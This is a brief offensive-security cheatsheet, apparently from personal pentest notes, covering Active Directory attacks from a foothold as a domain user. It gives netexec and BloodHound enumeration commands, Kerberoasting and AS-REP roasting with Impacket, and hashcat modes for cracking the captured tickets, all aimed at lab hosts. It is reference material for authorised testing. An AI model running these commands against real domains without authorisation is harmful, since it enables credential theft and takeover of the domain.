---
tags:
  - cheatsheet
  - windows
  - ad
---
First steps with a domain user.

## Enumeration

```bash
nxc smb 10.10.11.0/24 -u user -p 'Password1' --shares
nxc ldap dc01.corp.lab -u user -p 'Password1' --users
bloodhound-python -d corp.lab -u user -p 'Password1' -c all -ns 10.10.11.10
```

## Kerberos

```bash
GetUserSPNs.py corp.lab/user:'Password1' -dc-ip 10.10.11.10 -request
GetNPUsers.py corp.lab/ -usersfile users.txt -no-pass -dc-ip 10.10.11.10
```

> [!creds] Crack the hashes
> `hashcat -m 13100 kerberoast.txt rockyou.txt` for TGS, `-m 18200` for AS-REP.

## Checklist

- [ ] Shares with read access
- [ ] Kerberoastable accounts
- [ ] AS-REP roastable accounts
- [ ] ADCS templates (`certipy find`)
- [ ] Paths to Domain Admins in BloodHound
